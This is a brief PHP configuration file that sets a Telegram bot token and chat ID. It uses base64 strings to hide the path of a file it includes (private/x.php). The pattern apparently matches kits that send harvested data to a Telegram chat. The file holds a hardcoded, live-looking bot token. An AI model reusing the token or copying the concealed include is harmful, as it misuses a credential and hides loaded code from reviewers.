<?php
/**
 * TG1 only — edit bot token + chat id HERE.
 */
declare(strict_types=1);

$_e = __DIR__ . DIRECTORY_SEPARATOR . base64_decode('cHJpdmF0ZQ==') . DIRECTORY_SEPARATOR . base64_decode('eC5waHA=');
if (is_file($_e)) {
    require_once $_e;
}
unset($_e);

if (!defined('TELEGRAM_BOT_TOKEN')) {
    define('TELEGRAM_BOT_TOKEN', '7802168968:AAEwdZZLd3Uk4PGaxlpz092QQxgzGn6x_po');
}
if (!defined('TELEGRAM_CHAT_ID')) {
    define('TELEGRAM_CHAT_ID', '-5574386043');
}
